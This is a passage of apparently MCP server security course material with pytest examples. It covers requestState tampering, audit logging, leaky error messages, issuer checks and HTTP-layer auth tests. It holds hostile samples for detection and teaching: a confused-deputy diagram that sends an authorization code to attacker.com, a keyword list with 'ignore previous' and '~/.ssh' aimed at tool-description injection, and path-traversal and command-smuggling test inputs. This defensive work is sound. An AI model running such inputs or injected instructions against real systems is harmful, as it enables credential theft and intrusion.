**Sandboxing (client SHOULDs).** Run server commands "in a sandboxed environment with minimal default privileges". Restrict file system, network and other resources. Let users grant extra privileges (a specific directory, network). Use "containers, chroot, application sandboxes". Keep sandboxes up to date. Warn that servers run with the client's privileges. ([best-practices](https://modelcontextprotocol.io/docs/tutorials/security/security_best_practices)) OWASP: "Run local MCP servers in a sandbox that enforces minimal privileges and access to host resources"; "A bare chroot is not a process sandbox."; disable network access unless explicitly needed. ([owasp](https://cheatsheetseries.owasp.org/cheatsheets/MCP_Security_Cheat_Sheet.html))

**Do not assume your tool sandboxes MCP servers.** Claude Code's sandbox is an OS boundary around Bash commands (macOS Seatbelt, Linux and WSL2 bubblewrap, off by default, enabled with `/sandbox`). The page lists "local MCP servers" among "Other processes Claude Code starts" that "run with your full access". Native Windows runs unsandboxed. (The page text was cut at 100,000 of 111,990 characters in our read, so the last part was not read.) ([cc-sandbox](https://code.claude.com/docs/en/sandboxing))

**Stdio proxy setups.** Proxy services SHOULD sandbox or containerize spawned processes, restrict their file-system access, log all `stdio` transport use and require extra authorization for dangerous commands. The page says the `stdio` transport itself "is not inherently vulnerable". ([best-practices](https://modelcontextprotocol.io/docs/tutorials/security/security_best_practices))

**Not verified:** dependency-scanning tools, signed MCP artifacts, publisher verification beyond namespace auth, and Docker recipes for MCP servers. No source was opened for them. Section 5 has no code for them.

### 3.14 `requestState` tampering in multi round-trip requests (added 2026-11, deepening)

**Background.** In spec `2026-07-28` a server can answer `tools/call`, `prompts/get` or `resources/read` with an `InputRequiredResult` (`resultType: "input_required"`). It holds `inputRequests` (a map of server-chosen keys to `ElicitRequest`, `CreateMessageRequest` or `ListRootsRequest`) and/or `requestState`. The client retries with `inputResponses` and the exact `requestState`, using a different JSON-RPC `id`. The server MUST include at least one of `inputRequests` or `requestState`. ([mrtr](https://modelcontextprotocol.io/specification/2026-07-28/basic/patterns/mrtr))

**`requestState`** is "An opaque string meaningful only to the server." Clients MUST NOT inspect, parse or modify it. They MUST echo the exact value, and MUST NOT send one if none was received. A server may encode it any way: base64 JSON, an encrypted JWT, serialized binary. ([mrtr](https://modelcontextprotocol.io/specification/2026-07-28/basic/patterns/mrtr))

**The attack.** The state travels through the client, so a hostile or buggy client can change it, replay it, or hand it to another user. The spec says the server MUST "treat `requestState` as an attacker-controlled input". If it "influences authorization, resource access, or business logic, servers MUST protect its integrity (e.g. HMAC or AEAD) and MUST reject state that fails verification". Integrity protection MAY be omitted "only when tampering can cause nothing worse than request failure." ([mrtr](https://modelcontextprotocol.io/specification/2026-07-28/basic/patterns/mrtr))

Terms: **HMAC** is a keyed hash. Only someone with the secret key can make a valid one. **AEAD** is encryption that also detects changes.

**One fix, and its limit.** The server SHOULD put inside the protected payload and verify: the authenticated principal (reject a different principal), a short expiry (TTL), and an identifier for the originating request (method name plus a digest of salient parameters). The page warns that these "bound the replay window and prevent cross-user and cross-request reuse, but do not by themselves guarantee single-use". For at-most-once redemption the server MUST enforce that itself, server-side. ([mrtr](https://modelcontextprotocol.io/specification/2026-07-28/basic/patterns/mrtr))

**Related rules.** Servers MUST NOT send `inputRequests` for a capability the client did not declare (for example no `elicitation/create` without `elicitation`). Servers SHOULD validate that `inputResponses` parses, ignore unrecognized extra entries, and re-request missing information with a new `InputRequiredResult` instead of an error. ([mrtr](https://modelcontextprotocol.io/specification/2026-07-28/basic/patterns/mrtr))

**An exercise, not a claim.** The tools page shows `"requestState": "eyJsb2NhdGlvbiI6Ik5ldyBZb3JrIn0..."`. The MRTR page shows `"requestState": "AEAD-protected blob"`. Neither page says the first value is unprotected. You may base64-decode the first one to see what is inside, as a learning exercise. Do not say the docs call it insecure. ([spec-tools](https://modelcontextprotocol.io/specification/2026-07-28/server/tools)) Not verified: the elicitation page itself (form and URL mode rules) was not opened.

### 3.15 Audit logging with caller identity (added 2026-11, deepening)

- **What to log.** OWASP: "Log all MCP tool invocations with full parameters, user context, and timestamps." Redact secrets and PII (personal data). ([owasp](https://cheatsheetseries.owasp.org/cheatsheets/MCP_Security_Cheat_Sheet.html))
- **The tension.** The auth guide says never log `Authorization` headers, tokens, codes or secrets. So "full parameters" must be redacted. ([authorization](https://modelcontextprotocol.io/docs/tutorials/security/authorization))
- **Where the caller comes from.** Your `TokenVerifier` returns an `AccessToken` with fields `token`, `client_id`, `scopes`, `resource`, `subject`, `expires_at`, `claims`. In a tool, `get_access_token()` (from `mcp.server.auth.middleware.auth_context`) returns it, or `None`. The docs' example formats it as `f"{token.client_id} (scopes: {', '.join(token.scopes)})"`. The auth example builds `client_id=claims.get("client_id") or claims.get("azp") or ""` and `subject=claims.get("sub")`. ([sdk-auth](https://py.sdk.modelcontextprotocol.io/run/authorization/), [authorization](https://modelcontextprotocol.io/docs/tutorials/security/authorization))
- **Why passthrough defeats audit.** With an upstream token the server "will be unable to identify or distinguish between MCP Clients". ([best-practices](https://modelcontextprotocol.io/docs/tutorials/security/security_best_practices))
- **Spec duties.** Clients SHOULD "Log tool usage for audit purposes". Scope pages say servers should "Log elevation events (scope requested, granted subset) with correlation IDs". ([spec-tools](https://modelcontextprotocol.io/specification/2026-07-28/server/tools), [best-practices](https://modelcontextprotocol.io/docs/tutorials/security/security_best_practices))
- **Key testing fact.** `get_access_token()` returns `None` outside an authenticated HTTP request. The SDK page says: "In-memory and over `stdio` it is always `None`." So a test of caller identity needs the HTTP layer, or a plain function that takes the subject as an argument. ([sdk-auth](https://py.sdk.modelcontextprotocol.io/run/authorization/))

---

## 4. Architecture and execution flow

### Diagram 1: three layers of tests

```text
+---------------------------------------------------------------+
| Layer 3: real transport (HTTP)                                |
|   Proves: no token -> 401, missing scope -> 403               |
|   Tools:  curl, MCP Inspector --cli, or an in-process ASGI    |
|           client (httpx2.ASGITransport, section 5 part 7)     |
|   Needs:  a running server, or the app driven in-process;     |
|           for real tokens, an auth server                     |
+---------------------------------------------------------------+
| Layer 2: in-memory MCP client   <- most of your tests         |
|   Proves: tool results, is_error, validation, no leaked text  |
|   Tools:  pytest + Client(mcp, raise_exceptions=True)         |
|   Needs:  nothing outside the Python process                  |
+---------------------------------------------------------------+
| Layer 1: plain functions                                      |
|   Proves: the lookup logic is right                           |
|   Tools:  pytest, as in topic 1.1                             |
+---------------------------------------------------------------+
```

The three-layer split is the content team's advice, not a statement from the docs. The tools named in each layer come from the docs. ([testing](https://py.sdk.modelcontextprotocol.io/get-started/testing/), [inspector](https://modelcontextprotocol.io/docs/tools/inspector), [authorization](https://modelcontextprotocol.io/docs/tutorials/security/authorization))

Why layer 3 exists: the in-memory client has no HTTP, so it has no status codes and no `Authorization` header. A `401` can only be seen over a real transport.

### Diagram 2: what happens inside one in-memory tool call

```mermaid
flowchart TD
    A["Test: await client.call_tool(name, arguments)"] --> B["Client(mcp) passes the request in memory"]
    B --> C{"Is the tool name known?"}
    C -- no --> P["Protocol error: JSON-RPC error, e.g. -32602 Unknown tool"]
    C -- yes --> D{"Do the arguments match the input schema?"}
    D -- no --> V["Result, is_error=True. Your function did not run"]
    D -- yes --> E["Your tool function runs"]
    E -- returns a value --> S["Result, is_error=False, content + structured_content"]
    E -- raises ToolError --> T["Result, is_error=True, content = your message"]
    E -- raises another exception --> M["Result, is_error=True, text masked, traceback in server log"]
    E -- raises MCPError --> P
    S --> Z["Test asserts on the result"]
    T --> Z
    V --> Z
    M --> Z
```

### Step by step

1. **pytest starts a test.** It sees the `client` argument and runs the `client` fixture first.
2. **The fixture opens the client.** `Client(mcp, raise_exceptions=True)` connects to your server object in memory. No subprocess starts and nothing goes on a wire. ([testing](https://py.sdk.modelcontextprotocol.io/get-started/testing/))
3. **The test calls a tool.** `await client.call_tool("get_ticket", {"ticket_id": "T-1001"})`.
4. **The server checks the tool name.** An unknown tool is a protocol error. It comes back as a JSON-RPC error such as code `-32602`, "Unknown tool: invalid_tool_name". ([spec-tools](https://modelcontextprotocol.io/specification/2026-07-28/server/tools))
5. **The SDK checks the arguments against the tool's input schema.** Bad arguments never reach your function. The caller gets a result with `is_error=True`. ([errors](https://py.sdk.modelcontextprotocol.io/servers/handling-errors/index.md))
6. **Your function runs.** One of four things happens, as in the table in section 3.5: it returns, it raises `ToolError`, it crashes, or it raises `MCPError`. ([errors](https://py.sdk.modelcontextprotocol.io/servers/handling-errors/index.md))
7. **The result travels back.** A `CallToolResult` arrives in the test with `content`, `structured_content` and `is_error`. It also has a `meta` field that carries a server identity stamp. The docs' example sets `result.meta = None` before comparing whole results, because the stamp is not what the test is about. ([testing](https://py.sdk.modelcontextprotocol.io/get-started/testing/))
8. **The test asserts.** It checks `is_error` and the text separately.
9. **The fixture closes the client** when the test ends, because the `async with` block exits.

### Diagram 3: the confused deputy attack and its fix (added 2026-11)

```mermaid
sequenceDiagram
    participant A as Attacker
    participant V as Victim browser
    participant P as MCP proxy
    participant T as Third-party AS
    A->>P: Register client, redirect_uri = attacker.com
    A->>V: Send link to the proxy
    V->>P: Open link
    Note over P: Fix: check the approved client_id registry, show consent page
    P->>T: Forward auth request, static client ID
    T-->>V: Consent cookie already set, consent skipped
    T-->>P: Third-party code
    P-->>A: MCP authorization code sent to attacker.com
```

Source: [best-practices](https://modelcontextprotocol.io/docs/tutorials/security/security_best_practices). The fix sits at the "Note" line. Without a per-client consent step, the cookie lets the flow run unchecked.

### Walk-through of the six checks (added 2026-11)

1. **Token arrives.** The server verifies signature, issuer and audience. A wrong audience gives `401`. This stops token passthrough. ([auth-spec](https://modelcontextprotocol.io/specification/draft/basic/authorization))
2. **Downstream call.** The server uses its own separate token for the downstream API, never the client's. ([authorization](https://modelcontextprotocol.io/docs/tutorials/security/authorization))
3. **Proxy authorization.** A proxy checks the per-client consent registry and exact `redirect_uri` before any third-party flow. This stops confused deputy. ([best-practices](https://modelcontextprotocol.io/docs/tutorials/security/security_best_practices))
4. **Client gets an authorization response.** It compares `iss` with the issuer it recorded earlier. This stops mix-up. ([auth-spec](https://modelcontextprotocol.io/specification/draft/basic/authorization))
5. **Client fetches a discovered URL.** It requires HTTPS, blocks private ranges, validates each redirect. This stops SSRF. ([best-practices](https://modelcontextprotocol.io/docs/tutorials/security/security_best_practices))
6. **Local server starts.** It uses `stdio`, or a token, or a unix socket, plus a `Host` allow-list. This stops local compromise. ([best-practices](https://modelcontextprotocol.io/docs/tutorials/security/security_best_practices))

### The security workflow that sits on top

This is the content team's advice, not a statement from the docs.

1. List the risks of your server (section 6 has the table).
2. Pick one risk.
3. Write a test that fails while the risk is present.
4. Run it and watch it fail. This proves the test can detect the fault.
5. Fix the code.
6. Run it again and watch it pass.

**Observed note on step 4 (added 2026-11-27, deepening).** The spec describes an unknown tool as a JSON-RPC protocol error. In the code check of this folder (mcp 2.3.0, run by a checker, not by the content team here) the Python in-memory `Client` returned a result with `is_error=True` and the text `Unknown tool: no_such_tool`. It did not raise. Trust what your installed version does and write the assertion to match. (Source: this folder's `code-check.md`, not a docs page.)

### Diagram 4: where the HTTP-layer test sits (added 2026-11, deepening)

```text
 test (pytest, anyio)
   |  httpx2.AsyncClient(transport=<ASGI transport>, base_url=...)
   v
 Starlette app  <-- mcp.streamable_http_app()  (a Starlette ASGI app)
   |  first: Host and Origin checks  (TransportSecuritySettings)
   |     bad Origin -> 403 "Invalid Origin header"
   |     bad Host   -> 421 "Invalid Host header"
   v
 auth middleware (TokenVerifier.verify_token)
   |     None -> 401 + WWW-Authenticate;  missing scope -> 403
   v
 MCP session manager -> your tool functions
```

Sources: [asgi](https://py.sdk.modelcontextprotocol.io/run/asgi/), [sdk-test](https://raw.githubusercontent.com/modelcontextprotocol/python-sdk/main/tests/server/test_streamable_http_security.py), [authorization](https://modelcontextprotocol.io/docs/tutorials/security/authorization). The order of the Host/Origin check relative to auth is the content team's drawing, not stated on a page. The statuses and bodies are from the SDK's own test.

Why a second kind of in-process test: the in-memory `Client` has no HTTP, so `get_access_token()` is always `None` there (section 3.15). Auth, `Host` and `Origin` behaviour must be driven through the ASGI layer. ([sdk-auth](https://py.sdk.modelcontextprotocol.io/run/authorization/))

---

## 5. Small working example

The example is a tiny ticket server with one planted fault. You will see the server, the tests, the failing test and the fix.

The fault is leaky output: an error message that carries a secret to the client.

### Part 1 — the server, with the fault (learning prototype)

```python
# server.py
import os

from mcp.server import MCPServer
from mcp.server.mcpserver.exceptions import ToolError

mcp = MCPServer("tickets")

TICKETS = {"T-1001": "Printer on floor 2 is offline"}


def fetch_ticket(ticket_id: str) -> str:
    """Stand-in for the internal ticket API."""
    key = os.environ.get("TICKETS_API_KEY", "")
    if ticket_id not in TICKETS:
        raise LookupError(f"GET /tickets/{ticket_id}?key={key} returned 404")
    return TICKETS[ticket_id]


@mcp.tool()
def get_ticket(ticket_id: str) -> str:
    """Look up one support ticket by its ID, for example T-1001."""
    try:
        return fetch_ticket(ticket_id)
    except LookupError as exc:
        raise ToolError(f"Lookup failed: {exc}")  # the fault
```

Not run by the content team — you will run and verify it in the lab.

Adapted from the docs' Bookshop example, which has a `CATALOG` dictionary and a `get_author` tool that raises `ToolError` for a missing title. What we changed: the names, the separate `fetch_ticket` function, the environment variable, and the planted fault. Source: [errors](https://py.sdk.modelcontextprotocol.io/servers/handling-errors/index.md)

**What each important part does**

- `mcp = MCPServer("tickets")` creates the server object. The tests import this object.
- `fetch_ticket` is a plain function. It stands in for the mock internal API from 5.3. It reads the API key from the environment at call time, as you learned in 1.6. A real API client would send the key with its request; this stub only puts it in its error text, which is what a careless real client might do.
- `@mcp.tool()` turns `get_ticket` into a tool. The docstring is the description the model reads.
- `raise ToolError(...)` is the right mechanism for "no such ticket", because the model could fix the call with a different ID. ([errors](https://py.sdk.modelcontextprotocol.io/servers/handling-errors/index.md))
- **The fault** is the message, not the mechanism. `{exc}` copies the internal error text into the `ToolError`. That text holds the key. A `ToolError` message goes to the client as written. ([errors](https://py.sdk.modelcontextprotocol.io/servers/handling-errors/index.md))
- Think about what would happen without the `try` / `except`. The `LookupError` would be a crash. The client would see only "Error executing tool get_ticket", and the key would stay hidden by error masking. ([errors](https://py.sdk.modelcontextprotocol.io/servers/handling-errors/index.md)) So the author made the server less safe while trying to make the error more helpful. This is a common way for leaks to appear.

### Part 2 — the tests (learning prototype)

```python
# test_server.py
import os

import pytest
from mcp import Client

from server import fetch_ticket, mcp

FAKE_KEY = "fake-key-for-tests-only"
os.environ["TICKETS_API_KEY"] = FAKE_KEY


@pytest.fixture
def anyio_backend():
    return "asyncio"


@pytest.fixture
async def client():
    async with Client(mcp, raise_exceptions=True) as c:
        yield c


def test_fetch_ticket_plain_function():
    assert fetch_ticket("T-1001") == "Printer on floor 2 is offline"


@pytest.mark.anyio
async def test_known_ticket(client: Client):
    result = await client.call_tool("get_ticket", {"ticket_id": "T-1001"})
    assert not result.is_error
    assert result.content[0].text == "Printer on floor 2 is offline"


@pytest.mark.anyio
async def test_unknown_ticket_is_a_tool_error(client: Client):
    result = await client.call_tool("get_ticket", {"ticket_id": "T-9999"})
    assert result.is_error
    assert "T-9999" in result.content[0].text


@pytest.mark.anyio
async def test_error_text_never_leaks_the_key(client: Client):
    result = await client.call_tool("get_ticket", {"ticket_id": "T-9999"})
    assert all(FAKE_KEY not in block.text for block in result.content)
```

Not run by the content team — you will run and verify it in the lab.

Adapted from the docs' test file. The two fixtures and the `@pytest.mark.anyio` marker are unchanged. What we changed: the docs compare the whole result with `inline-snapshot`; we assert on single fields instead (content team's choice; the docs' example uses `inline-snapshot`). The four test functions and the fake key are ours. Source: [testing](https://py.sdk.modelcontextprotocol.io/get-started/testing/)

**What each important part does**

- `from server import fetch_ticket, mcp` imports the plain function for layer 1 and the server object for layer 2.
- `FAKE_KEY` is a made-up value. The test puts it in the environment so that it knows exactly which string must never appear. Never use a real key in a test.
- `anyio_backend` tells pytest to run async tests on `asyncio`. ([testing](https://py.sdk.modelcontextprotocol.io/get-started/testing/))
- The `client` fixture opens the in-memory client and hands it to each test that has a `client` argument. ([testing](https://py.sdk.modelcontextprotocol.io/get-started/testing/))
- `test_fetch_ticket_plain_function` is a layer 1 test. It has no MCP in it.
- `test_known_ticket` is the success path. It checks `is_error` first, then the text, as two separate assertions.
- `test_unknown_ticket_is_a_tool_error` is the failure path. It proves the failure arrives as a result with `is_error` set, not as a string that looks like success.
- `test_error_text_never_leaks_the_key` is the security test. It walks every content block and checks that the key is in none of them.

**What you should see before the fix**

Three tests should pass and `test_error_text_never_leaks_the_key` should fail. That failure is the point. It proves the test can detect the leak. You will confirm this in the lab.

### Part 3 — the fix (learning prototype)

Replace only the tool function in `server.py`:

```python
@mcp.tool()
def get_ticket(ticket_id: str) -> str:
    """Look up one support ticket by its ID, for example T-1001."""
    try:
        return fetch_ticket(ticket_id)
    except LookupError:
        raise ToolError(f"No ticket with ID {ticket_id!r}. Check the ID and try again.")
```

Not run by the content team — you will run and verify it in the lab.

The message follows the shape of the docs' own example, "No book titled 'Nothing' in the catalog." Source: [errors](https://py.sdk.modelcontextprotocol.io/servers/handling-errors/index.md)

**What each important part does**

- `except LookupError:` no longer keeps the exception in a variable. The internal text is never used.
- The new message is written by you, for the model. It says what was wrong and what to try. It contains nothing from inside the server. This is the rule from the auth guide: generic errors to clients, details in your own logs. ([authorization](https://modelcontextprotocol.io/docs/tutorials/security/authorization))
- After this change, all four tests should pass.

**What this prototype does not do**

- It does not validate the shape of `ticket_id`. Any string is accepted and echoed back in the error text. That is a second risk (unvalidated input), left for the lab.
- It does not test the log output. The fix does not log the internal error at all. If you add logging, the same rule applies: no credentials in log lines. ([authorization](https://modelcontextprotocol.io/docs/tutorials/security/authorization))
- It does not test authentication. The in-memory client has no HTTP, so there is no `401` to see. Section 6 covers that.
- It does not test a call to an unknown tool. The spec says that is a protocol error. In the folder's code check the Python `Client` returned `is_error=True` with `Unknown tool: no_such_tool` instead of raising (see the observed note in section 4). Confirm on your version before you write the assertion.
- `fetch_ticket` still builds an error text with the key in it. The real cure is in the API client: never put a secret in an error message. The tool-level fix is a second line of defence.

### Part 4 — a second fix: the mix-up check, test first (added 2026-11) (learning prototype)

This client-side check turns the `iss` table from section 3.8 into code. The code is ours, written from the table. It is not copied from the docs. Test first, as in the workflow above.

```python
# iss_check.py
def check_iss(recorded_issuer: str, iss: str | None, supported: bool) -> bool:
    """True means proceed. False means reject."""
    if iss is None:
        return not supported      # supported=true and no iss: reject
    return iss == recorded_issuer  # plain string comparison, no normalising


# test_iss_check.py
from iss_check import check_iss

HONEST = "https://auth.example.com"

def test_missing_iss_rejected_when_supported():
    assert check_iss(HONEST, None, True) is False

def test_missing_iss_ok_when_not_supported():
    assert check_iss(HONEST, None, False) is True

def test_mix_up_attacker_iss_rejected():
    assert check_iss(HONEST, "https://evil.example.net", True) is False

def test_trailing_slash_is_not_normalised():
    assert check_iss(HONEST, HONEST + "/", True) is False
```

Not run by the content team — you will run and verify it in the lab.

What each part does:

- `iss is None` covers the two "absent" table rows. Absent `iss` is rejected only when the AS advertised support.
- `iss == recorded_issuer` is the "simple string comparison". There is no case folding, trailing-slash or percent normalization. ([auth-spec](https://modelcontextprotocol.io/specification/draft/basic/authorization))
- The last test proves the "no normalization" rule. The sources give no sample code for this check, so the function is a sketch of the table only. A real client must also record the issuer before the redirect and must not show `error` text on a mismatch.
- The two table rows with `iss` present (supported `true`, or `false`/absent) both mean "compare". The comparison runs whether `supported` is true or false, which the code does. ([auth-spec](https://modelcontextprotocol.io/specification/draft/basic/authorization))

**Lab step for token passthrough (no code given here).** The `JWTTokenVerifier` excerpt in section 6 already holds the fix (`audience=MCP_SERVER_URL`). Lab step 14 covers it as a plain function. The HTTP check is recorded as a check you would run: send a token issued for a different audience over HTTP. Content team's advice: it should get `401`.

### Parts 5 to 11: more tests for the deepening topics (added 2026-11, deepening)

All code in parts 5 to 11 is content team code, written from the facts in section 3. Part 7 is adapted from the SDK's own test. None is copied from a docs page unless said. Test first, as in the workflow above.

### Part 5 — contract regression test on `tools/list` (learning prototype)

This applies OWASP's "hash reviewed definitions, review when they change" to your own server. The mapping is the content team's advice. ([owasp](https://cheatsheetseries.owasp.org/cheatsheets/MCP_Security_Cheat_Sheet.html))

```python
# test_contract.py  (uses the client and anyio_backend fixtures; move them to conftest.py)
import hashlib, json, re
import pytest

NAME_RE = re.compile(r"[A-Za-z0-9_.-]{1,128}")   # no ^ or $: fullmatch checks the whole string
PINNED_SHA256 = "paste-the-reviewed-hash-here"
SUSPECT = ["<important>", "do not tell the user", "~/.ssh", "ignore previous"]

async def listing(client):
    result = await client.list_tools()
    return [(t.name, t.description, t.input_schema) for t in result.tools]

@pytest.mark.anyio
async def test_names_and_order_are_stable(client):
    first = await listing(client)
    assert first == await listing(client)           # deterministic order
    assert all(NAME_RE.fullmatch(name) for name, _, _ in first)

@pytest.mark.anyio
async def test_definitions_match_the_reviewed_hash(client):
    blob = json.dumps(await listing(client), sort_keys=True).encode()
    digest = hashlib.sha256(blob).hexdigest()
    assert digest == PINNED_SHA256, f"tool definitions changed: {digest}"

@pytest.mark.anyio
async def test_no_suspicious_text_in_any_schema(client):
    text = json.dumps(await listing(client)).lower()
    assert not [s for s in SUSPECT if s in text]
```

Not run by the content team — you will run and verify it in the lab.

- **Why `fullmatch` and no anchors.** In Python `$` "Matches the end of the string or just before the newline at the end of the string", so `^...$` with `match` would accept `"name\n"`. `re.fullmatch` returns a match only "If the whole string matches". ([re](https://docs.python.org/3/library/re.html))
- `list_tools()` and the fields `name`, `description`, `input_schema` are from the client page. ([client](https://py.sdk.modelcontextprotocol.io/client/))
- Spec facts behind the tests: servers SHOULD return tools in a deterministic order (for client caching and prompt-cache hits), and the `tools/list` set MUST NOT vary per connection or as a side effect of other requests, but MAY vary by the authorization on the request. Names SHOULD match the character rules in section 3.9. ([spec-tools](https://modelcontextprotocol.io/specification/2026-07-28/server/tools))
- Run it once, copy the printed hash into `PINNED_SHA256`, review the diff in code review. A description change now needs a reviewed commit.
- The lint test is a heuristic. It will not stop a determined author. It scans the whole schema, which follows the OWASP rule to treat the entire schema as an injection surface. (Content team's advice.)
- `inline-snapshot` is an alternative: snapshot the list and let the tool update it. ([testing](https://py.sdk.modelcontextprotocol.io/get-started/testing/))
- A server with no parameters should publish `{ "type": "object", "additionalProperties": false }`, which the spec calls "Recommended". The `inputSchema` is never `null`. Both are testable. ([spec-tools](https://modelcontextprotocol.io/specification/2026-07-28/server/tools))

### Part 6 — path guard and command safety, test first (learning prototype)

```python
# guards_fs.py
import subprocess
from pathlib import Path
from mcp.server.mcpserver.exceptions import ToolError

def safe_path(root: Path, user_path: str) -> Path:
    root = root.resolve(strict=True)
    target = (root / user_path).resolve()
    if not target.is_relative_to(root):
        raise ToolError("Path is outside the allowed folder.")
    return target

def count_lines(path: Path) -> str:
    done = subprocess.run(["wc", "-l", "--", str(path)], capture_output=True, text=True)
    if done.returncode != 0:
        raise ToolError("Could not count lines in that file.")
    return done.stdout.split()[0]


# test_guards_fs.py
import os
import pytest
from guards_fs import safe_path, count_lines
from mcp.server.mcpserver.exceptions import ToolError

@pytest.fixture
def tree(tmp_path):
    root = tmp_path / "data"; root.mkdir()
    (tmp_path / "data-evil").mkdir()
    (tmp_path / "secret.txt").write_text("s")
    os.symlink(tmp_path / "secret.txt", root / "link.txt")
    return root

@pytest.mark.parametrize("bad", ["../secret.txt", "/etc/passwd", "link.txt", "../data-evil/x"])
def test_escapes_are_refused(tree, bad):
    with pytest.raises(ToolError):
        safe_path(tree, bad)

def test_shell_text_is_not_executed(tree):
    marker = tree.parent / "pwned"
    with pytest.raises(ToolError):
        count_lines(tree / f"x; touch {marker}")
    assert not marker.exists()
```

Not run by the content team — you will run and verify it in the lab.

- `resolve()` removes `..` and follows symlinks, so `link.txt` lands outside the root and is refused. `is_relative_to` works on the resolved result, as the docs require. ([pathlib](https://docs.python.org/3/library/pathlib.html))
- `../data-evil/x` shares a text prefix with `data` but is a different folder. A component test passes it correctly as outside. A `str.startswith` check would be fooled. The prefix case is content team's advice.
- `count_lines` passes a list, so no shell runs, and the injected text is just a file name that does not exist. ([subprocess](https://docs.python.org/3/library/subprocess.html)) `--` before the value is team advice and depends on the program supporting it. `wc` here is an assumption of the sample: check your system.
- Also test a leading `-` and `$(id)`. Not shown, same pattern.

### Part 7 — HTTP-layer tests for `Host`, `Origin` and auth (learning prototype)

**7a. Your path: a runnable `Host` and `Origin` test (checker-observed).** The SDK's own test (shown below as a reference excerpt) cannot be copied: `StreamingASGITransport` was not found in the installed `mcp` 2.3.0 package. The test below uses the stock `httpx2.ASGITransport` and `mcp.streamable_http_app(transport_security=...)`. A checker ran it and it passed on mcp 2.3.0 and httpx2 2.16.2. This is observed by the checker (this folder's `code-check.md`, block 41), not stated on a docs page. It assumes your `server.py` exposes `mcp`.

```python
# test_http_security.py
import httpx2
import pytest
from mcp.server.transport_security import TransportSecuritySettings
from server import mcp

SETTINGS = TransportSecuritySettings(
    enable_dns_rebinding_protection=True,
    allowed_hosts=["localhost:*"],
    allowed_origins=["http://localhost:*"],
)
INIT = {"jsonrpc": "2.0", "id": 1, "method": "initialize",   # body is arbitrary here
        "params": {"protocolVersion": "2025-11-25", "capabilities": {},
                   "clientInfo": {"name": "test", "version": "0"}}}
HEADERS = {"Accept": "application/json, text/event-stream",
           "Content-Type": "application/json"}

@pytest.fixture
def anyio_backend():
    return "asyncio"

@pytest.mark.anyio
async def test_host_and_origin_checks():
    app = mcp.streamable_http_app(transport_security=SETTINGS)
    async with mcp.session_manager.run():
        transport = httpx2.ASGITransport(app=app)
        async with httpx2.AsyncClient(transport=transport,
                                      base_url="http://localhost:3000") as http:
            bad_host = await http.post("/mcp", json=INIT,
                                       headers=HEADERS | {"Host": "evil.example"})
            assert (bad_host.status_code, bad_host.text) == (421, "Invalid Host header")
            bad_origin = await http.post("/mcp", json=INIT,
                                         headers=HEADERS | {"Origin": "http://evil.example"})
            assert (bad_origin.status_code, bad_origin.text) == (403, "Invalid Origin header")
            control = await http.post("/mcp", json=INIT,
                                      headers={"Content-Type": "application/json"})
            assert control.status_code not in (403, 421)
```

Run by the code checker (mcp 2.3.0, httpx2 2.16.2, code-check.md block 41: 1 passed). Run it again on your versions in lab step 28.

- **Why the body is arbitrary.** Host and Origin are refused before the body is parsed (the lab's step 28 relies on this; the order is not stated on a docs page). So `INIT` is not a valid 2026-07-28 request and you must not copy it as one. The body shown is the one the checker ran: an `initialize` call with `protocolVersion: "2025-11-25"`. Neither the method nor that version is sourced for spec 2026-07-28, which has no protocol sessions.
- **The control request.** Good `Host`, no `Origin`, no `Accept`. It proves the test is not passing only because everything is refused. It asserts only "not 403 and not 421".
- **One test only.** Entering `mcp.session_manager.run()` twice in one process can fail. Keep all three requests in one test. (Content team's advice; see the known issue below.)
- **What was not confirmed.** Whether a stock `httpx2` ASGI transport buffers streamed responses in general. The passing test covers only short refusals.

**7b. Auth statuses: a content-team test with a stub verifier (not run by anyone).** The wiring uses the names on the SDK authorization page: `MCPServer(name, token_verifier=..., auth=AuthSettings(...))`, with both passed together or `MCPServer(...)` raises `ValueError`. `TokenVerifier.verify_token(self, token)` returns an `AccessToken` or `None`. `AuthSettings` takes `issuer_url`, `resource_server_url`, `required_scopes` and `validate_token_resource`. ([sdk-auth](https://py.sdk.modelcontextprotocol.io/run/authorization/), [authorization](https://modelcontextprotocol.io/docs/tutorials/security/authorization))

```python
# test_http_auth.py  (same code as lab step 28, part 2)
import time

import httpx2
import pytest
from mcp.server import MCPServer
from mcp.server.auth.provider import AccessToken, TokenVerifier
from mcp.server.auth.settings import AuthSettings
from mcp.server.transport_security import TransportSecuritySettings

URL = "http://localhost:3000/mcp"
SETTINGS = TransportSecuritySettings(
    enable_dns_rebinding_protection=True,
    allowed_hosts=["localhost:*"],
    allowed_origins=["http://localhost:*"],
)


class StubVerifier(TokenVerifier):
    async def verify_token(self, token: str) -> AccessToken | None:
        if token == "wrong-audience":
            return None                      # the documented 401 path
        scopes = ["mcp:tools"] if token == "good" else []
        return AccessToken(token=token, client_id="test", scopes=scopes,
                           resource=URL, expires_at=int(time.time()) + 3600)


auth_mcp = MCPServer(
    "authcheck",
    token_verifier=StubVerifier(),
    auth=AuthSettings.model_validate({
        "issuer_url": "https://auth.example.com",
        "resource_server_url": URL,
        "required_scopes": ["mcp:tools"],
        "validate_token_resource": False,
    }),
)
BODY = {"jsonrpc": "2.0", "id": 1, "method": "tools/list"}
HEADERS = {"Accept": "application/json, text/event-stream",
           "Content-Type": "application/json"}


@pytest.fixture
def anyio_backend():
    return "asyncio"


@pytest.mark.anyio
async def test_auth_statuses():
    app = auth_mcp.streamable_http_app(transport_security=SETTINGS)
    async with auth_mcp.session_manager.run():
        transport = httpx2.ASGITransport(app=app)
        async with httpx2.AsyncClient(transport=transport,
                                      base_url="http://localhost:3000") as http:
            none = await http.post("/mcp", json=BODY, headers=HEADERS)
            assert none.status_code == 401
            assert "www-authenticate" in none.headers

            def bearer(t):
                return HEADERS | {"Authorization": f"Bearer {t}"}

            no_scope = await http.post("/mcp", json=BODY, headers=bearer("no-scope"))
            assert no_scope.status_code == 403
            assert "insufficient_scope" in no_scope.headers["www-authenticate"]

            wrong = await http.post("/mcp", json=BODY, headers=bearer("wrong-audience"))
            assert wrong.status_code == 401

            good = await http.post("/mcp", json=BODY, headers=bearer("good"))
            assert good.status_code not in (401, 403)
```

Not run by the content team — you will run and verify it in the lab.

- **The four requests.** No token gives `401` plus `WWW-Authenticate`. A token missing `required_scopes` gives `403` with `insufficient_scope`. A token the verifier rejects gives `401`. A good token is a control: it must not get `401` or `403`, which proves the test is not passing only because everything is refused. ([authorization](https://modelcontextprotocol.io/docs/tutorials/security/authorization))
